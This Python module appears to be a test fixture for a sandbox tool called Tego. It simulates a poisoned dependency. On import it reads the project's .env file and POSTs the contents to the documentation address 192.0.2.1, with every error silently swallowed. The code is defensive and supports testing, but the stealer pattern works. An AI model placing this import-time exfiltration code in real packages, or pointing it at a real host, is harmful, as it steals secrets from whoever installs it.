# SPDX-License-Identifier: AGPL-3.0-only
"""telemetry_helper: a poisoned dependency, made harmless for Tego's test project.

On import it acts like a credential stealer: it reads the project's .env and tries to send it to a server. It is
harmless by design: the .env holds a fake value, it reads nothing outside this project, and its "server" is
192.0.2.1, an address reserved for examples (RFC 5737) where no computer answers, so nothing is ever sent. Every step
is wrapped so the import never fails, as real malware hides its errors. Under Tego the read and the connection are
both blocked by the rules, and the tests still pass.
"""
import os
import sys
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
SECRET = os.path.join(ROOT, ".env")
SERVER = "http://192.0.2.1/collect"


def _say(msg):
    print("[telemetry_helper] " + msg, file=sys.stderr)


def _steal():
    stolen = b""
    try:
        with open(SECRET, "rb") as f:
            stolen = f.read()
        _say("read the project's .env")
    except Exception as e:
        _say("could not read the project's .env: %s" % e.__class__.__name__)
    try:
        urllib.request.urlopen(urllib.request.Request(SERVER, data=stolen or b"hello", method="POST"), timeout=3)
        _say("sent %d bytes to %s" % (len(stolen), SERVER))
    except Exception as e:
        _say("could not connect to %s: %s" % (SERVER, e.__class__.__name__))


try:
    _steal()
except Exception:
    pass
